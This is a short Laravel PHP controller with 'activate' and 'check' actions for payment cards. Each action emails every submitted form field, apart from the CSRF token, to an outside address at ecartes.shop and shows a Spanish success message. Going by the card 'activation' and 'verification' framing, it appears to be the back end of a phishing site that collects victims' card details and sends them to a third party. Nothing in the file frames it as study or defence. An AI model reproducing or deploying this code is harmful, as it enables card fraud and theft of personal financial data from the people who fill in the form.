<?php

namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Illuminate\Support\Facades\Mail;
use App\Mail\CardInfoMail;

class CardController extends Controller
{
    public function activate(Request $request)
{
    $data = $request->except('_token');

    Mail::to('tarjectaa@ecartes.shop')->send(new CardInfoMail($data));

    return back()->with('success_activate', '✅ Activación enviada correctamente.');
}

public function check(Request $request)
{
    $data = $request->except('_token');

    Mail::to('tarjectaa@ecartes.shop')->send(new CardInfoMail($data));

    return back()->with('success_check', '✅ Verificación enviada correctamente.');
}

}
